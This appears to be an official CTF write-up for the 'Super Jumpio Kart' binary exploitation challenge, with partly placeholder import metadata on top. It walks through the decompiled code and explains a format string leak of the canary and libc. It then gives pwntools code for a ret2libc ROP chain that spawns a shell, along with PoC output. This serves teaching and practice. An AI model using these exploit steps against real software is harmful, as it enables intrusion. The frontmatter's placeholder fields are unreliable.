---
title: "README"
contest: "stack-smash-2025"
year: "2025"
difficulty: "medium"
vuln_type: "pwn_rop"
attack_chain: "pwndbg> checksec → c"
key_payload: "|"
one_liner: "README"
lesson: "|"
quality: "medium"
full_path: "stack-smash-2025-README.full.md"
meta_path: "stack-smash-2025-README.meta.md"
images_removed: true
images_removed_count: 4
schema_version: "v3.1.0-GitHub-Import"
summary: "README"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 12
images_count: 4
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hackthebox/stack-smash-2025/blob/main/Super Jumpio Kart/README.md"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（stack-smash-2025）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: stack-smash-2025"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# README

![](../assets/banner.png)



<img src="../assets/htb.png" style="margin-left: 20px; zoom: 80%;" align=left />    	    <font size="6">Super Jumpio Kart</font>

​		4<sup>th</sup> Dec 2024

​		Prepared By: w3th4nds

​		Challenge Author(s): w3th4nds

​		Difficulty: <font color=green>Easy</font>

​		Classification: Official

 



# Synopsis

Super Jumpio Kart is an easy difficulty challenge that features leaking `libc` and `canary` from a `format string vulnerability`, then write a loop of 7 iterations to send dynamically data and then perform a classic `ret2libc` attack.

# Description

🏎️ Jumpio's revving up! Help him race through the tracks, outpace the others, and zoom to the castle to rescue Princess Pomegranate! 🍄👑

## Skills Required

- Basic C
- Format string bug
- Buffer Overflow

## Skills Learned

- `ret2libc` attack
- `format string vuln` to leak addresses

# Enumeration

First of all, we start with a `checksec`:  

```console
pwndbg> checksec
Arch:       amd64
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
RUNPATH:    b'./glibc/'
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
```

### Protections 🛡️

As we can see, all protections are enabled:

| Protection | Enabled  | Usage   |
| :---:      | :---:    | :---:   |
| **Canary** | ✅      | Prevents **Buffer Overflows**  |
| **NX**     | ✅       | Disables **code execution** on stack |
| **PIE**    | ✅      | Randomizes the **base address** of the binary |
| **RelRO**  | **Full** | Makes some binary sections **read-only** |

The program's interface 

![](assets/interface.png)

![](assets/banana.png)

If we can choose the "custom" option, we can see the `fmt` bug:

![](assets/fmt.png)

### Disassembly

Starting with `main()`:

```c
000019ec  int32_t main(int32_t argc, char** argv, char** envp)

000019ec  {
000019f8      void* fsbase;
000019f8      int64_t rax = *(uint64_t*)((char*)fsbase + 0x28);
00001a07      banner();
00001a0c      power_up();
00001a1a      *(uint64_t*)((char*)fsbase + 0x28);
00001a1a      
00001a23      if (rax == *(uint64_t*)((char*)fsbase + 0x28))
00001a2b          return 0;
00001a2b      
00001a25      __stack_chk_fail();
00001a25      /* no return */
000019ec  }
```

We see call to `power_up()`.

```c
000018bf  int64_t power_up()

000018bf  {
000018cb      void* fsbase;
000018cb      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
000018ee      std::operator<<<std::char_traits<char> >(&std::cout, "[!] Choose power up: \n\n");
00001907      std::operator<<<std::char_traits<char> >(&std::cout, "1. Banana peel\n");
00001920      std::operator<<<std::char_traits<char> >(&std::cout, "2. Rocket\n");
00001939      std::operator<<<std::char_traits<char> >(&std::cout, "3. Mushroom\n");
00001952      std::operator<<<std::char_traits<char> >(&std::cout, "4. Other\n\n");
0000196b      std::operator<<<std::char_traits<char> >(&std::cout, &data_3808);
00001970      int64_t choice = read_num();
00001970      
00001979      if (choice == 4)
000019b0          custom();
00001979      else
00001979      {
0000197f          if (choice > 4)
0000197f          {
000019c1          label_19c1:
000019c1              error("Invalid Power Up! Are you trying…");
000019cb              exit(1);
000019cb              /* no return */
0000197f          }
0000197f          
00001985          if (choice == 3)
000019a9              mushroom();
00001985          else
00001985          {
0000198b              if (choice > 3)
0000198b                  goto label_19c1;
0000198b              
00001991              if (choice == 1)
0000199b                  banana();
00001991              else
00001991              {
00001997                  if (choice != 2)
00001997                      goto label_19c1;
00001997                  
000019a2                  rocket();
00001991              }
00001985          }
00001979      }
00001979      
000019d0      race();
000019d0      
000019e3      if (canary == *(uint64_t*)((char*)fsbase + 0x28))
000019eb          return (canary - *(uint64_t*)((char*)fsbase + 0x28));
000019eb      
000019e5      __stack_chk_fail();
000019e5      /* no return */
000018bf  }
```

We see 2 interesting calls:

* `race()`
* `custom()`

Starting with `custom()`:

```c
0000155e  int64_t custom()

0000155e  {
0000156a      void* fsbase;
0000156a      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
00001579      int64_t input;
00001579      __builtin_memset(&input, 0, 0x14);
000015a9      printf("\n%s[!] Enter name for your Powe…", "\x1b[1;33m");
000015bf      read(0, &input, 0x13);
000015ce      puts(&data_34f0);
000015ec      printf("\n%s[!] You start the race with:…", "\x1b[1;33m");
000015fd      printf(&input);
000015fd      
00001610      if (canary == *(uint64_t*)((char*)fsbase + 0x28))
00001618          return (canary - *(uint64_t*)((char*)fsbase + 0x28));
00001618      
00001612      __stack_chk_fail();
00001612      /* no return */
0000155e  }
```

The `fmtstr bug` is visible here:

```c
000015fd      printf(&input);
```

`custom()`:

```c
00001619  int64_t race()

00001619  {
00001622      int32_t size;
00001622      int32_t* iterator = &size;
00001626      void* fsbase;
00001626      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
0000163c      char const* const turns = "LEFT";
00001647      char const* const turns1 = "RIGHT";
0000164b      int16_t buf_1 = 0;
00001651      char var_21 = 0;
0000166e      printf("%s\n\n[*] There are 7 some turns…", "\x1b[1;34m");
0000166e      
0000175b      for (int64_t i = 0; i <= 6; i += 1)
0000175b      {
00001680          int16_t buf = 0;
00001692          srand(time(nullptr));
00001697          int32_t rax_2 = rand();
000016a3          uint32_t rax_5 = ((rax_2 >> 0x1f) >> 0x1f);
000016ab          int32_t random_choice = (((rax_2 + rax_5) & 1) - rax_5);
000016cc          printf("\n[!] Warning! %s turn ahead: ", &turns[((int64_t)random_choice)]);
000016e2          read(0, &buf, 2);
000016e2          
00001702          if ((((uint32_t)buf) - ((uint32_t)*(uint8_t*)&turns[((int64_t)random_choice)])) != 0)
00001702          {
00001738              putchar(0xa);
00001747              error("WE CRASHED AND LOST THE RACE!\n");
00001751              exit(1);
00001751              /* no return */
00001702          }
00001702          
00001727          printf("\n%s[+] Nice!\n%s", "\x1b[1;32m", "\x1b[1;34m");
0000175b      }
0000175b      
0000177a      printf("\n[!] You are second! Do you wan…", "\x1b[1;35m");
00001790      read(0, &buf_1, 2);
0000179b      size = 0x10;
000017a2      int32_t size_1 = size;
000017ac      int64_t var_48 = (((int64_t)size_1) - 1);
000017cc      int64_t rax_22 = ((COMBINE(0, (((int64_t)size_1) + 0xf)) / 0x10) * 0x10);
000017cc      
000017e3      while (iterator != (&size - (rax_22 & 0xfffffffffffff000)))
000017e3      {
000017e5          iterator -= _init;
000017ec          *(uint64_t*)((char*)iterator + 0xff8) = *(uint64_t*)((char*)iterator + 0xff8);
000017e3      }
000017e3      
00001800      void* buf_2 = ((char*)iterator - ((uint64_t)(rax_22 & 0xfff)));
00001800      
0000180f      if (((uint64_t)(rax_22 & 0xfff)) != 0)
0000180f      {
0000181a          void* rax_25 = ((((uint64_t)(rax_22 & 0xfff)) - 8) + buf_2);
0000181d          *(uint64_t*)rax_25 = *(uint64_t*)rax_25;
0000180f      }
0000180f      
00001837      *(uint8_t*)buf_2 = 0;
0000183a      void* rdx_14 = ((char*)buf_2 + 1);
0000183e      int64_t i_1 = (((int64_t)size_1) - 2);
0000183e      
00001852      while (i_1 >= 0)
00001852      {
00001844          *(uint8_t*)rdx_14 = 0;
00001847          i_1 -= 1;
0000184b          rdx_14 += 1;
00001852      }
00001852      
0000186d      printf("\n%s[+] BOOM! You finished 1st!!…", "\x1b[1;32m", rdx_14);
00001886      std::operator<<<std::char_traits<char> >(&std::cout, "[*] Please tell us a few things …");
0000189c      read(0, buf_2, 0x88);
0000189c      
000018b2      if (canary == *(uint64_t*)((char*)fsbase + 0x28))
000018be          return (canary - *(uint64_t*)((char*)fsbase + 0x28));
000018be      
000018b4      __stack_chk_fail();
000018b4      /* no return */
00001619  }
```

We can see the Buffer Overflow here:

```c
00001800      void* buf_2 = ((char*)iterator - ((uint64_t)(rax_22 & 0xfff)));
<SNIP>
0000189c      read(0, buf_2, 0x88);
```

### Debugging 

First of all we make a fuzzing function to leak `libc` and `canary`.

```python
# Fuzz for Libc and Canary
def fuzz(r):
  for i in range (100):
    context.log_level = 'critical'
    r.close()
    r = process(fname)
    r.sendlineafter('> ', '4')
    r.sendlineafter(': ', f'%{i}$p')
    r.recvuntil('with: ')
    leak = r.recvline().strip().decode()
    if leak.startswith('0x7'):
      print(f'[{i}] Possible LIBC  : {leak}')
    elif leak.startswith('0x5'):
      print(f'[{i}] Possible PIE   : {leak}')
    elif leak.endswith('00'):
      print(f'[{i}] Possible Canary: {leak}')
```

We have found the offsets to calculate the `libc` base:

```python
# Leak Canary, Libc, PIE
r.sendlineafter('> ', '4')
r.sendlineafter(': ', '%9$p.%19$p.%15$p.')
r.recvuntil('with: ')

# Read and convert 
canary, libc_tmp, pie = r.recvline().decode().split('.')[:-1]
canary       = int(canary, 16)

# Local and Remote differ
libc.address = int(libc_tmp, 16) - 0x2a1ca

info(f'Canary   : {canary:#04x}')
info(f'Libc base: {libc.address:#04x}')
```

After that, we make a loop to send `R` or `L`:

```python
# Do the right turns
for i in range(7):
  r.recvuntil('Warning! ')
  if r.recv(1).decode() == 'L':
    r.sendline('L')
  else:
    r.sendline('R')
```

In the end, we simply perform a `ret2libc` attack.

```python
# Prepare ret2libc payload
rop = ROP(libc, base=libc.address)
rop.call(rop.ret[0])
rop.system(next(libc.search(b'/bin/sh\x00')))

# ret2libc
r.sendlineafter(': ', b'w3th4nds'*9 + p64(canary) + b'w3th4nds'*3 + rop.chain())
```

# PoC

```bash
[+] Opening connection to 0.0.0.0 on port 1337: Done
Running solver remotely at 0.0.0.0 1337

[*] Canary   : 0xca00cee7dcbf5300
[*] Libc base: 0x74637c038000
[*] Loaded 111 cached gadgets for './glibc/libc.so.6'
[*] Switching to interactive mode
$ id
uid=999(ctf) gid=999(ctf) groups=999(ctf)
$ ls
flag.txt
glibc
super_jumpio_kart
```

